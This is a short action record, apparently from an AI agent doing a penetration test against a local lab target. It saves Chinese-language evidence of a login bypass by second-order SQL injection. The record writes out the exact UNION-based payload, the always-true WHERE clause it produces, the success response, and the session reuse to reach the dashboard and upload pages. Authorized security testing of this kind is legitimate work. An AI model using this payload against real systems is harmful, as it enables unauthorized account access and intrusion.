# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"登录绕过成功（127.0.0.1:32827）：第二段校验查询将第一段返回值拼入 SQL。利用嵌套注入：username = xxx' UNION SELECT \"admin' OR password=MD5('zzz\")# 使第一段返回恶意 username 字符串，第二段查询变成 WHERE username='admin' OR password=MD5('zzz')#（恒真），POST password=zzz。响应 {\"response\":\"Success\"}，dashboard.php 200/2766 非登录页。有效会话已建立，以 PHPSESSID 携带请求 dashboard/upload。","evidence_id":"login_bypassed","identifier":"save_bypass"}
```

